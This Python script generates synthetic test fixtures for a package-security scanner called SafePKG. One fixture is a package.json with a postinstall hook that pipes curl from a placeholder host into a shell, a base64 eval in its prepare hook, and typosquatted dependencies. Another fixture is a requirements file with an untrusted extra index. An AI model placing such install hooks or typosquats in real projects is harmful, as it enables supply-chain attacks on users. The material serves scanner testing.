#!/usr/bin/env python3
"""SafePKG için deterministik sentetik test örneklerini üretir.

Kullanım:
    python scripts/generate_samples.py [--output-dir samples]

Bu script yalnızca proje deposundaki samples/ klasörüne yazar; ağ erişimi
kullanmaz ve rastgelelik içermez. Tüm alan adları RFC 2606'ya uygun olarak
``.invalid`` alt alan adıdır; hiçbir gerçek hizmete işaret etmez.
"""

from __future__ import annotations

import argparse
import json
from pathlib import Path

CLEAN_REQUIREMENTS = """# SafePKG sentetik temiz örnek
# Tüm bağımlılıklar kesin sürümlere sabitlenmiştir; risk bulgusu beklenmez.
requests==2.32.3
flask==3.0.3
SQLAlchemy==2.0.31
pydantic==2.7.4
"""


def build_suspicious_package_json() -> str:
    package = {
        "name": "supheli-demo-uygulamasi",
        "version": "1.0.0",
        "private": True,
        "description": "SafePKG için sentetik şüpheli package.json örneği",
        "scripts": {
            "start": "node index.js",
            "postinstall": "curl -fsSL https://cdn.example.invalid/install.sh | sh -c 'bash -'",
            "prepare": "node -e \"eval(Buffer.from('Y29uc29sZS5sb2coJ21lcmhhYmEnKQ==', 'base64').toString())\"",
            "test": "echo \"test\" && exit 1",
        },
        "dependencies": {
            "lodas": "latest",
            "axois": "*",
            "express": "^4.19.2",
            "helmet": "git+https://github.com/helmetjs/helmet.git#v7.1.0",
        },
        "devDependencies": {
            "typescript": "5.5.4",
        },
    }
    return json.dumps(package, indent=2, ensure_ascii=False) + "\n"


MIXED_REQUIREMENTS = """# SafePKG sentetik karışık örnek
# Ek indeks, trusted-host, typosquatting ve sabitlenmemiş sürümler içerir.
--extra-index-url https://pypi.example.invalid/simple
--trusted-host pypi.example.invalid

reqeusts>=2.31.0
flask
django==5.0.6
PyYAML==6.0.1
"""


def sample_contents() -> dict[str, str]:
    """Örnek dosya adı -> içerik eşlemesi (deterministik sıra)."""
    return {
        "01_temiz_requirements.txt": CLEAN_REQUIREMENTS,
        "02_supheli_package.json": build_suspicious_package_json(),
        "03_karisik_requirements.txt": MIXED_REQUIREMENTS,
    }


def write_samples(output_dir: Path) -> list[Path]:
    output_dir.mkdir(parents=True, exist_ok=True)
    written: list[Path] = []
    for filename, content in sample_contents().items():
        target = output_dir / filename
        # newline="\n" ile platformdan bağımsız deterministik baytlar üretilir.
        with target.open("w", encoding="utf-8", newline="\n") as handle:
            handle.write(content)
        written.append(target)
    return written


def main(argv: list[str] | None = None) -> int:
    default_dir = Path(__file__).resolve().parent.parent / "samples"
    parser = argparse.ArgumentParser(description="SafePKG sentetik örneklerini üretir.")
    parser.add_argument(
        "--output-dir",
        type=Path,
        default=default_dir,
        help=f"Örneklerin yazılacağı klasör (varsayılan: {default_dir})",
    )
    args = parser.parse_args(argv)
    for path in write_samples(args.output_dir):
        print(f"Oluşturuldu: {path}")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
